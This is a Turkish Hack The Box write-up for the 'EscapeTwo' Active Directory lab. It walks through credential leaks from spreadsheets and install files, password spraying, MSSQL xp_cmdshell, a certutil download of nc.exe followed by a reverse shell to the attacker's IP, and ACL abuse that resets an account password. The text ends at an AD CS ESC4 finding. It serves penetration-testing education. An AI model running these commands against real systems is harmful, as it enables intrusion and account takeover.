---
title: "Hack The Box — EscapeTwo Writeup"
date: "2026-12-02"
tags: ["Active Directory", "MSSQL", "Credential Leak", "Password Spraying", "ACL Abuse", "AD CS ESC4", "Pass-the-Hash"]
excerpt: "Bir SMB paylaşımındaki .xlsx dosyasının içine gömülü düz metin parolalardan başlayan zincir; password spraying, MSSQL üzerinden xp_cmdshell ile reverse shell, kurulum dosyasında bulunan servis hesabı parolası, BloodHound ile tespit edilen WriteOwner ACL zafiyetinin istismarı ve son olarak bir ESC4 sertifika şablonu zafiyetiyle Domain Admin hash'inin ele geçirilip Pass-the-Hash ile root'a ulaşılması."
read: "16 dk"
---

EscapeTwo makinesi, gerçek dünyada çok sık karşılaşılan bir "credential leakage" zincirinin AD ortamında nasıl tam yetkiye dönüştüğünü gösteren güzel bir örnek. SMB paylaşımındaki bir Excel dosyasından sızan parolalarla başlıyoruz, password spraying ile MSSQL'e `sa` olarak giriyoruz, `xp_cmdshell` üzerinden shell alıyoruz, kurulum dosyasında bulduğumuz bir servis parolasıyla WinRM'e geçiyoruz, BloodHound'un işaret ettiği bir **WriteOwner** ACL zafiyetini istismar ediyoruz ve bunun açtığı yoldan bir AD CS şablonundaki **ESC4** zafiyetini kullanarak Domain Admin sertifikası alıp Pass-the-Hash ile root flag'e ulaşıyoruz.

---

## 1. Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.232.128 -oN nmap.txt
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-02 10:46 -0500
Nmap scan report for 10.129.232.128
Host is up (0.19s latency).
Not shown: 65509 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-02 15:47:03Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-02T15:48:40+00:00; +1s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.sequel.htb, DNS:sequel.htb, DNS:SEQUEL
| Not valid before: 2025-06-26T11:46:45
|_Not valid after:  2124-06-08T17:00:40
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info:
|   10.129.232.128:1433:
|     Target_Name: SEQUEL
|     NetBIOS_Domain_Name: SEQUEL
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: sequel.htb
|     DNS_Computer_Name: DC01.sequel.htb
|     DNS_Tree_Name: sequel.htb
|_    Product_Version: 10.0.17763
| ms-sql-info:
|   10.129.232.128:1433:
|     Version:
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49693/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49694/tcp open  msrpc         Microsoft Windows RPC
49695/tcp open  msrpc         Microsoft Windows RPC
49700/tcp open  msrpc         Microsoft Windows RPC
49724/tcp open  msrpc         Microsoft Windows RPC
49743/tcp open  msrpc         Microsoft Windows RPC
49803/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Neden:** Tam port taraması her zaman ilk adım — gizli servisleri kaçırmamak için `-p-` ile tüm 65535 portu tarıyoruz. Sonuç bir Domain Controller: Kerberos, LDAP, SMB açık ve dikkat çeken bir detay — **1433/MSSQL** açık, bu nadir görülür ve genelde ekstra bir saldırı yüzeyi demektir. Düşük yetkili bir domain kullanıcısı (`rose:KxEPkKe6R8su`) ile başlıyoruz; önce SMB'ye odaklanıyoruz.

```bash
nxc smb 10.129.232.128 --generate-hosts-file hosts
echo "10.129.232.128 DC01.sequel.htb sequel.htb DC01" >> /etc/hosts
```

**Neden:** AD ortamlarında Kerberos ve LDAP, domain adının DNS üzerinden çözülebilmesini bekler. `/etc/hosts`'a eklemeden birçok araç (Kerberos auth gerektirenler özellikle) hatalı çalışır.

---

## 2. SMB Paylaşım Keşfi — Accounting Department

```bash
nxc smb 10.129.232.128 -u rose -p KxEPkKe6R8su --shares
```

```text
SMB         10.129.232.128  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.128  445    DC01             [+] sequel.htb\rose:KxEPkKe6R8su
SMB         10.129.232.128  445    DC01             [*] Enumerated shares
SMB         10.129.232.128  445    DC01             Share           Permissions     Remark
SMB         10.129.232.128  445    DC01             -----           -----------     ------
SMB         10.129.232.128  445    DC01             Accounting Department READ
SMB         10.129.232.128  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.232.128  445    DC01             C$                              Default share
SMB         10.129.232.128  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.232.128  445    DC01             NETLOGON        READ            Logon server share
SMB         10.129.232.128  445    DC01             SYSVOL          READ            Logon server share
SMB         10.129.232.128  445    DC01             Users           READ
```

**Neden:** Elimizdeki geçerli credential ile hangi paylaşımlara erişimimiz olduğunu listeliyoruz. `Accounting Department` paylaşımı `rose` için okunabilir — kurumsal ortamlarda bu tip departman paylaşımları genelde unutulmuş hassas dosyalar barındırır, bu yüzden önceliğimiz burası.

```bash
smbclient //10.129.232.128/'Accounting Department' -U 'rose'
```

```text
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Jun  9 06:52:21 2024
  ..                                  D        0  Sun Jun  9 06:52:21 2024
  accounting_2024.xlsx                A    10217  Sun Jun  9 06:14:49 2024
  accounts.xlsx                       A     6780  Sun Jun  9 06:52:07 2024

        6367231 blocks of size 4096. 867487 blocks available
smb: \> mget *
```

**Neden:** Paylaşımdaki iki `.xlsx` dosyasını indiriyoruz, muhasebe dosyaları genelde parola/hesap listesi gibi içerikler barındırır.

---

## 3. .xlsx İçinde Düz Metin Parola Sızıntısı

`.xlsx` dosyaları aslında birer ZIP arşividir. İçindeki `sharedStrings.xml`, dosyada geçen tüm metinleri (hücre içerikleri dahil) düz metin olarak tutar.

```bash
unzip accounts.xlsx -d extracted_accounts.xlsx
```

```text
Archive:  accounts.xlsx
file #1:  bad zipfile offset (local header sig):  0
  inflating: extracted_accounts.xlsx/xl/workbook.xml
  inflating: extracted_accounts.xlsx/xl/theme/theme1.xml
  inflating: extracted_accounts.xlsx/xl/styles.xml
  inflating: extracted_accounts.xlsx/xl/worksheets/_rels/sheet1.xml.rels
  inflating: extracted_accounts.xlsx/xl/worksheets/sheet1.xml
  inflating: extracted_accounts.xlsx/xl/sharedStrings.xml
  inflating: extracted_accounts.xlsx/_rels/.rels
  inflating: extracted_accounts.xlsx/docProps/core.xml
  inflating: extracted_accounts.xlsx/docProps/app.xml
  inflating: extracted_accounts.xlsx/docProps/custom.xml
  inflating: extracted_accounts.xlsx/[Content_Types].xml
```

**Neden:** Excel bazen dosyayı "düzeltilmiş" (repaired) formatta kaydettiği için standart zip header'ı bozuk görünebilir; `unzip` yine de içindeki XML'leri çıkarabiliyor, bize yeten de bu.

```bash
cat extracted_accounts.xlsx/xl/sharedStrings.xml
```

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="25" uniqueCount="24"><si><t xml:space="preserve">First Name</t></si><si><t xml:space="preserve">Last Name</t></si><si><t xml:space="preserve">Email</t></si><si><t xml:space="preserve">Username</t></si><si><t xml:space="preserve">Password</t></si><si><t xml:space="preserve">Angela</t></si><si><t xml:space="preserve">Martin</t></si><si><t xml:space="preserve">angela@sequel.htb</t></si><si><t xml:space="preserve">angela</t></si><si><t xml:space="preserve">0fwz7Q4mSpurIt99</t></si><si><t xml:space="preserve">Oscar</t></si><si><t xml:space="preserve">Martinez</t></si><si><t xml:space="preserve">oscar@sequel.htb</t></si><si><t xml:space="preserve">oscar</t></si><si><t xml:space="preserve">86LxLBMgEWaKUnBG</t></si><si><t xml:space="preserve">Kevin</t></si><si><t xml:space="preserve">Malone</t></si><si><t xml:space="preserve">kevin@sequel.htb</t></si><si><t xml:space="preserve">kevin</t></si><si><t xml:space="preserve">Md9Wlq1E5bZnVDVo</t></si><si><t xml:space="preserve">NULL</t></si><si><t xml:space="preserve">sa@sequel.htb</t></si><si><t xml:space="preserve">sa</t></si><si><t xml:space="preserve">MSSQLP@ssw0rd!</t></si>
```

Bu XML'i düzenli bir forma çevirip `notes.txt` olarak kaydettim:

```text
First Name: Angela
Last Name: Martin
Email: angela@sequel.htb
Username: angela
Password: 0fwz7Q4mSpurIt99


First Name: Oscar
Last Name: Martinez
Email: oscar@sequel.htb
Username: oscar
Password: 86LxLBMgEWaKUnBG


First Name: Kevin
Last Name: Malone
Email: kevin@sequel.htb
Username: kevin
Password: Md9Wlq1E5bZnVDVo


First Name: NULL
Email: sa@sequel.htb
Username: sa
Password: MSSQLP@ssw0rd!
```

**Neden önemli:** Dört kimlik bilgisi elde ettik — biri (`sa`) doğrudan MSSQL'in yerel yönetici hesabına işaret ediyor. Bu, Office dosyalarının içine düz metin parola gömmenin klasik bir örneği ve çoğu kullanıcı `.xlsx`'in aslında bir ZIP arşivi olduğunun farkında bile değildir.

---

## 4. RID Brute Force — Kullanıcı Listesi

```bash
nxc smb 10.129.232.128 -u rose -p KxEPkKe6R8su --rid-brute
```

```text
SMB         10.129.232.128  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.128  445    DC01             [+] sequel.htb\rose:KxEPkKe6R8su
SMB         10.129.232.128  445    DC01             498: SEQUEL\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.232.128  445    DC01             500: SEQUEL\Administrator (SidTypeUser)
SMB         10.129.232.128  445    DC01             501: SEQUEL\Guest (SidTypeUser)
SMB         10.129.232.128  445    DC01             502: SEQUEL\krbtgt (SidTypeUser)
SMB         10.129.232.128  445    DC01             512: SEQUEL\Domain Admins (SidTypeGroup)
SMB         10.129.232.128  445    DC01             513: SEQUEL\Domain Users (SidTypeGroup)
SMB         10.129.232.128  445    DC01             514: SEQUEL\Domain Guests (SidTypeGroup)
SMB         10.129.232.128  445    DC01             515: SEQUEL\Domain Computers (SidTypeGroup)
SMB         10.129.232.128  445    DC01             516: SEQUEL\Domain Controllers (SidTypeGroup)
SMB         10.129.232.128  445    DC01             517: SEQUEL\Cert Publishers (SidTypeAlias)
SMB         10.129.232.128  445    DC01             518: SEQUEL\Schema Admins (SidTypeGroup)
SMB         10.129.232.128  445    DC01             519: SEQUEL\Enterprise Admins (SidTypeGroup)
SMB         10.129.232.128  445    DC01             520: SEQUEL\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.232.128  445    DC01             521: SEQUEL\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.232.128  445    DC01             522: SEQUEL\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.232.128  445    DC01             525: SEQUEL\Protected Users (SidTypeGroup)
SMB         10.129.232.128  445    DC01             526: SEQUEL\Key Admins (SidTypeGroup)
SMB         10.129.232.128  445    DC01             527: SEQUEL\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.232.128  445    DC01             553: SEQUEL\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.232.128  445    DC01             571: SEQUEL\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.232.128  445    DC01             572: SEQUEL\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.232.128  445    DC01             1000: SEQUEL\DC01$ (SidTypeUser)
SMB         10.129.232.128  445    DC01             1101: SEQUEL\DnsAdmins (SidTypeAlias)
SMB         10.129.232.128  445    DC01             1102: SEQUEL\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.232.128  445    DC01             1103: SEQUEL\michael (SidTypeUser)
SMB         10.129.232.128  445    DC01             1114: SEQUEL\ryan (SidTypeUser)
SMB         10.129.232.128  445    DC01             1116: SEQUEL\oscar (SidTypeUser)
SMB         10.129.232.128  445    DC01             1122: SEQUEL\sql_svc (SidTypeUser)
SMB         10.129.232.128  445    DC01             1128: SEQUEL\SQLServer2005SQLBrowserUser$DC01 (SidTypeAlias)
SMB         10.129.232.128  445    DC01             1129: SEQUEL\SQLRUserGroupSQLEXPRESS (SidTypeAlias)
SMB         10.129.232.128  445    DC01             1601: SEQUEL\rose (SidTypeUser)
SMB         10.129.232.128  445    DC01             1602: SEQUEL\Management Department (SidTypeGroup)
SMB         10.129.232.128  445    DC01             1603: SEQUEL\Sales Department (SidTypeGroup)
SMB         10.129.232.128  445    DC01             1604: SEQUEL\Accounting Department (SidTypeGroup)
SMB         10.129.232.128  445    DC01             1605: SEQUEL\Reception Department (SidTypeGroup)
SMB         10.129.232.128  445    DC01             1606: SEQUEL\Human Resources Department (SidTypeGroup)
SMB         10.129.232.128  445    DC01             1607: SEQUEL\ca_svc (SidTypeUser)
```

```bash
nxc smb 10.129.232.128 -u rose -p KxEPkKe6R8su --rid-brute | grep -i SidTypeUser
```

```text
SMB                      10.129.232.128  445    DC01             500: SEQUEL\Administrator (SidTypeUser)
SMB                      10.129.232.128  445    DC01             501: SEQUEL\Guest (SidTypeUser)
SMB                      10.129.232.128  445    DC01             502: SEQUEL\krbtgt (SidTypeUser)
SMB                      10.129.232.128  445    DC01             1000: SEQUEL\DC01$ (SidTypeUser)
SMB                      10.129.232.128  445    DC01             1103: SEQUEL\michael (SidTypeUser)
SMB                      10.129.232.128  445    DC01             1114: SEQUEL\ryan (SidTypeUser)
SMB                      10.129.232.128  445    DC01             1116: SEQUEL\oscar (SidTypeUser)
SMB                      10.129.232.128  445    DC01             1122: SEQUEL\sql_svc (SidTypeUser)
SMB                      10.129.232.128  445    DC01             1601: SEQUEL\rose (SidTypeUser)
SMB                      10.129.232.128  445    DC01             1607: SEQUEL\ca_svc (SidTypeUser)
```

**Neden:** `rose` düşük yetkili olsa da normal bir domain kullanıcısı RID enumeration yapabilir (bu, AD'nin tasarımından kaynaklanan bilinen bir bilgi sızıntısı); bu bize geçerli kullanıcı adlarının tam listesini (`michael, ryan, oscar, sql_svc, ca_svc` dahil) veriyor. `sql_svc` ve `ca_svc` isimleri "servis hesabı" olduklarını ele veriyor — bunlar ilerleyen adımlarda hedefimiz olacak.

---

## 5. Password Spraying

RID brute ile çıkan kullanıcı adlarını `users.txt`, xlsx'ten çıkan parolaları `passwords.txt` yapıp çapraz deniyoruz.

```bash
nxc smb 10.129.232.128 -u users.txt -p passwords.txt --continue-on-success
```

```text
SMB         10.129.232.128  445    DC01             [+] sequel.htb\oscar:86LxLBMgEWaKUnBG
```

**Neden:** Her kullanıcıyı her parola ile tek tek denemek yerine, elde ettiğimiz tüm kullanıcı/parola kombinasyonlarını toplu olarak deniyoruz (password spraying). `oscar` eşleşti — parola yeniden kullanımı, kurumsal ortamlarda en sık rastlanan zafiyetlerden biri.

Parolalardan biri (`MSSQLP@ssw0rd!`) ismen MSSQL'e işaret ettiği için aynı spray'i doğrudan MSSQL servisine karşı da deniyoruz:

```bash
nxc mssql 10.129.232.128 -u users.txt -p passwords.txt --continue-on-success --local-auth
```

```text
MSSQL       10.129.232.128  1433   DC01             [+] DC01\sa:MSSQLP@ssw0rd! (Pwn3d!)
```

**Neden önemli:** `sa:MSSQLP@ssw0rd!` — MSSQL'in yerel sysadmin hesabı ele geçti ve `Pwn3d!` etiketi bunun doğrudan kod çalıştırmaya (xp_cmdshell) açık olduğunu gösteriyor.

---

## 6. MSSQL — xp_cmdshell ve Reverse Shell

```bash
impacket-mssqlclient sequel.htb/sa:'MSSQLP@ssw0rd!'@DC01.sequel.htb
```

```text
[*] Encryption required, switching to TLS
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (sa  dbo@master)> enable_xp_cmdshell
INFO(DC01\SQLEXPRESS): Line 185: Configuration option 'show advanced options' changed from 1 to 1. Run the RECONFIGURE statement to install.
INFO(DC01\SQLEXPRESS): Line 185: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (sa  dbo@master)> RECONFIGURE
SQL (sa  dbo@master)> xp_cmdshell powershell ping 10.10.14.24
output
--------------------------------------------------------
NULL
Pinging 10.10.14.24 with 32 bytes of data:
Reply from 10.10.14.24: bytes=32 time=122ms TTL=63
Reply from 10.10.14.24: bytes=32 time=121ms TTL=63
Reply from 10.10.14.24: bytes=32 time=121ms TTL=63
Reply from 10.10.14.24: bytes=32 time=122ms TTL=63
NULL
Ping statistics for 10.10.14.24:
    Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
    Minimum = 121ms, Maximum = 122ms, Average = 121ms
NULL
```

**Neden:** `sa` hesabıyla bağlandıktan sonra `xp_cmdshell`'i (varsayılan olarak kapalı gelen, OS komutu çalıştırmaya yarayan genişletilmiş prosedür) aktif ediyoruz. Komut çalıştırmayı doğruladıktan sonra, hedefin bize (Kali'ye) giden yolun açık olup olmadığını — yani outbound bağlantının serbest olduğunu — `ping` ile kontrol ediyoruz. Bu, bir sonraki adımda dosya indirme/reverse shell'in çalışıp çalışmayacağını önceden gösteriyor.

```sql
xp_cmdshell powershell curl 10.10.14.24/Invoke-PowerShellTcp.ps1 -outfile C:\\progrmadata\\Invoke-PowerShellTcp.ps1
```
```text
curl : Unable to connect to the remote server
```

HTTP sunucusu henüz ayakta değildi / yanlış porttaydı, ayrıca hedef yoldaki `progrmadata` klasörü de mevcut değildi:

```sql
xp_cmdshell dir \programdata
```
```text
 Volume in drive C has no label.
 Volume Serial Number is 3705-289D
 Directory of C:\programdata
01/04/2025  07:08 AM    <DIR>          Package Cache
01/04/2025  08:24 AM    <DIR>          regid.1991-06.com.microsoft
09/14/2018  11:19 PM    <DIR>          SoftwareDistribution
11/05/2022  11:03 AM    <DIR>          ssh
09/14/2018  11:19 PM    <DIR>          USOPrivate
11/05/2022  11:03 AM    <DIR>          USOShared
06/08/2024  08:34 AM    <DIR>          VMware
               0 File(s)              0 bytes
               7 Dir(s)   3,794,317,312 bytes free
```

**Neden:** Doğru yazım hatasını (`progrmadata` → `programdata`) `dir` ile teyit ettik. Doğru yolu ve `certutil`'i (Windows'ta önceden yüklü, dosya indirmeye yarayan bir LOLBin) kullanarak `nc.exe`'yi indiriyoruz:

```sql
EXEC master..xp_cmdshell 'certutil -urlcache -split -f http://10.10.14.24:8000/nc.exe C:\ProgramData\nc.exe'
```
```text
output
---------------------------------------------------
****  Online  ****
  0000  ...
  6e00
CertUtil: -URLCache command completed successfully.
NULL
```

**Neden tırnak değişimi:** `xp_cmdshell 'komut'` bazı cmd.exe sözdiziminde hata verdi (`Incorrect syntax near '\'`); çift tırnağa geçmek ve `EXEC master..xp_cmdshell` biçimini kullanmak bu parse sorununu çözdü.

```sql
xp_cmdshell "C:\ProgramData\nc.exe -e cmd.exe 10.10.14.24 9001"
```

```bash
rlwrap nc -lvnp 9001
```

```text
listening on [any] 9001 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.232.128] 61331
Microsoft Windows [Version 10.0.17763.6640]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
sequel\sql_svc
```

**Neden önemli:** `nc.exe`'yi `-e cmd.exe` parametresiyle çalıştırarak bize bağlanan (reverse) bir shell elde ediyoruz. MSSQL servisi `sequel\sql_svc` olarak çalıştığı için shell'imiz o hesabın yetkisinde geliyor — artık dosya sistemine erişimimiz var.

---

## 7. Kurulum Dosyasında Parola Sızıntısı — SQLSVCPASSWORD

```cmd
cd C:\SQL2019\ExpressAdv_ENU
type sql-Configuration.INI
```

```ini
[OPTIONS]
ACTION="Install"
QUIET="True"
FEATURES=SQL
INSTANCENAME="SQLEXPRESS"
INSTANCEID="SQLEXPRESS"
RSSVCACCOUNT="NT Service\ReportServer$SQLEXPRESS"
AGTSVCACCOUNT="NT AUTHORITY\NETWORK SERVICE"
AGTSVCSTARTUPTYPE="Manual"
COMMFABRICPORT="0"
COMMFABRICNETWORKLEVEL=""0"
COMMFABRICENCRYPTION="0"
MATRIXCMBRICKCOMMPORT="0"
SQLSVCSTARTUPTYPE="Automatic"
FILESTREAMLEVEL="0"
ENABLERANU="False"
SQLCOLLATION="SQL_Latin1_General_CP1_CI_AS"
SQLSVCACCOUNT="SEQUEL\sql_svc"
SQLSVCPASSWORD="WqSZAF6CysDQbGb3"
SQLSYSADMINACCOUNTS="SEQUEL\Administrator"
SECURITYMODE="SQL"
SAPWD="MSSQLP@ssw0rd!"
ADDCURRENTUSERASSQLADMIN="False"
TCPENABLED="1"
NPENABLED="1"
BROWSERSVCSTARTUPTYPE="Automatic"
IAcceptSQLServerLicenseTerms=True
```

**Neden önemli:** SQL Server'ın otomatik kurulum (unattended install) dosyaları, servis hesabının parolasını (`SQLSVCPASSWORD`) ve `sa` parolasını (`SAPWD`) düz metin olarak saklar ve kurulumdan sonra genelde silinmeyi unutur. Shell'imizle dosya sistemini gezerken bu dosyayı bulduk; `SEQUEL\sql_svc` hesabının gerçek **domain** parolası burada açığa çıkıyor: **`WqSZAF6CysDQbGb3`**.

---

## 8. İkinci Password Spray — ryan ve sql_svc

```bash
nxc smb 10.129.232.128 -u users.txt -p WqSZAF6CysDQbGb3 --continue-on-success
```

```text
SMB         10.129.232.128  445    DC01             [+] sequel.htb\ryan:WqSZAF6CysDQbGb3
SMB         10.129.232.128  445    DC01             [+] sequel.htb\sql_svc:WqSZAF6CysDQbGb3
```

**Neden:** Bulduğumuz yeni parolayı tekrar tüm kullanıcı listesine karşı deniyoruz. Parola iki hesapta birden tutuyor (parola yeniden kullanımı) — `ryan` normal bir domain kullanıcısı ve WinRM'e sahip, bu yüzden oraya geçiyoruz.

---

## 9. User Flag

```bash
evil-winrm -i 10.129.232.128 -u ryan -p 'WqSZAF6CysDQbGb3'
```

```text
*Evil-WinRM* PS C:\Users\ryan\Documents> cd ..
*Evil-WinRM* PS C:\Users\ryan> cd Desktop
*Evil-WinRM* PS C:\Users\ryan\Desktop> ls

    Directory: C:\Users\ryan\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/2/2026   7:41 AM             34 user.txt

*Evil-WinRM* PS C:\Users\ryan\Desktop> cat user.txt
4a217e150b22df5267f5b355c950375d
```

**Neden:** `ryan`'ın parolası WinRM için de geçerli (5985 portu nmap'te açık görünüyordu), bu yüzden `evil-winrm` ile tam interaktif bir PowerShell oturumu alıyoruz — bundan sonrası AD içi yetki yükseltme (privilege escalation) olacak.

---

## 10. BloodHound — WriteOwner ACL Zafiyeti

```bash
bloodhound-python --dns-tcp -ns 10.129.232.128 -d sequel.htb -u 'ryan' -p 'WqSZAF6CysDQbGb3' -c all
```

**Neden:** Elimizde geçerli bir domain kullanıcısı varken, AD'deki tüm ACL ilişkilerini, grup üyeliklerini ve yetki zincirlerini haritalamak için BloodHound ile veri topluyoruz. Toplanan veride kritik bir ACL ilişkisi çıktı:

> **Ryan kullanıcısının, `ca_svc` kullanıcısı üzerinde `WriteOwner` (Sahipliği Yazma/Değiştirme) yetkisi var.**

**Neden önemli:** `WriteOwner`, hedef nesnenin sahibini kendimiz yapabileceğimiz anlamına gelir. Nesnenin sahibi olduğumuzda, üzerine istediğimiz ACE'yi (örneğin `GenericAll`) ekleyip o kullanıcının parolasını sıfırlayabiliriz — bu da `ca_svc` hesabını tamamen ele geçirmemizi sağlar.

---

## 11. ACL Abuse — ca_svc Parolasını Sıfırlama

PowerView'u hedefe yükleyip import ediyoruz:

```text
*Evil-WinRM* PS C:\Users\ryan\Documents> upload /home/kali/powerview.ps1 C:\Users\ryan\Documents\PowerView.ps1
Info: Uploading /home/kali/powerview.ps1 to C:\Users\ryan\Documents\PowerView.ps1
Data: 597580 bytes of 597580 bytes copied
Info: Upload successful!
*Evil-WinRM* PS C:\Users\ryan\Documents> Import-Module .\PowerView.ps1
```

**Adım 1 - Sahipliği `ryan`'a devret:**
```powershell
Set-DomainObjectOwner -Identity "ca_svc" -OwnerIdentity "ryan"
```

**Adım 2 - Kendimize tam yetki (ACE) ekle:**
```powershell
Add-DomainObjectAcl -TargetIdentity "ca_svc" -PrincipalIdentity "ryan" -Rights All
```

**Neden iki adım gerekti:** Sahip olmak tek başına yetki vermez; `-Rights All` ile açıkça `GenericAll` benzeri bir ACE eklememiz gerekiyor. (İlk denemede `-Rights All` parametresi atlanmıştı ve parola değişikliği `Access is denied` hatası verdi; ikinci denemede doğru şekilde eklendi.)

**Adım 3 - Parolayı sıfırla:**
```powershell
Set-DomainUserPassword -Identity "ca_svc" -AccountPassword (ConvertTo-SecureString 'Password123!' -AsPlainText -Force)
```

```bash
nxc smb 10.129.232.128 -u ca_svc -p 'Password123!'
```

```text
SMB         10.129.232.128  445    DC01             [+] sequel.htb\ca_svc:Password123!
```

**Neden önemli:** `ca_svc` artık bizim kontrolümüzde. İsmi ("CA" - Certificate Authority) bu hesabın sertifika servisleriyle ilişkili olduğunu düşündürüyor, bu yüzden sıradaki adımda AD CS (Active Directory Certificate Services) zafiyetlerine bakıyoruz.

---

## 12. AD CS — ESC4 Zafiyeti Keşfi

`ca_svc`, ismen bir CA (Certificate Authority) servis hesabı — bu yüzden Active Directory Certificate Services'i inceliyoruz.

```bash
certipy-ad find -u 'ca_svc@sequel.htb' -p 'Password123!' -dc-ip 10.129.232.128 -stdout -vulnerable
```

```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 15 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'sequel-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'sequel-DC01-CA'
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : sequel-DC01-CA
    DNS Name                            : DC01.sequel.htb
    Certificate Subject                 : CN=sequel-DC01-CA, DC=sequel, DC=htb
    Certificate Serial Number           : 152DBD2D8E9C079742C0F3BFF2A211D3
    Certificate Validity Start          : 2024-06-08 16:50:40+00:00
    Certificate Validity End            : 2124-06-08 17:00:40+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : SEQUEL.HTB\Administrators
      Access Rights
        ManageCa                        : SEQUEL.HTB\Administrators
                                          SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
        ManageCertificates              : SEQUEL.HTB\Administrators
                                          SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
        Enroll                          : SEQUEL.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : DunderMifflinAuthentication
    Display Name                        : Dunder Mifflin Authentication
    Certificate Authorities             : sequel-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireDns
                                          SubjectRequireCommonName
    Enrollment Flag                     : PublishToDs
                                          AutoEnrollment
    Extended Key Usage                  : Client Authentication
                                          Server Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1000 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Permissions
      Enrollment Permissions
        Enrollment Rights               : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : SEQUEL.HTB\Enterprise Admins
        Full Control Principals         : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
                                          SEQUEL.HTB\Cert Publishers
        Write Owner Principals          : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
                                          SEQUEL.HTB\Cert Publishers
        Write Dacl Principals           : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
                                          SEQUEL.HTB\Cert Publishers
        Write Property Enroll           : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
    [+] User Enrollable Principals      : SEQUEL.HTB\Cert Publishers
    [+] User ACL Principals             : SEQUEL.HTB\Cert Publishers
    [!] Vulnerabilities
      ESC4                              : User has dangerous permissions.
```

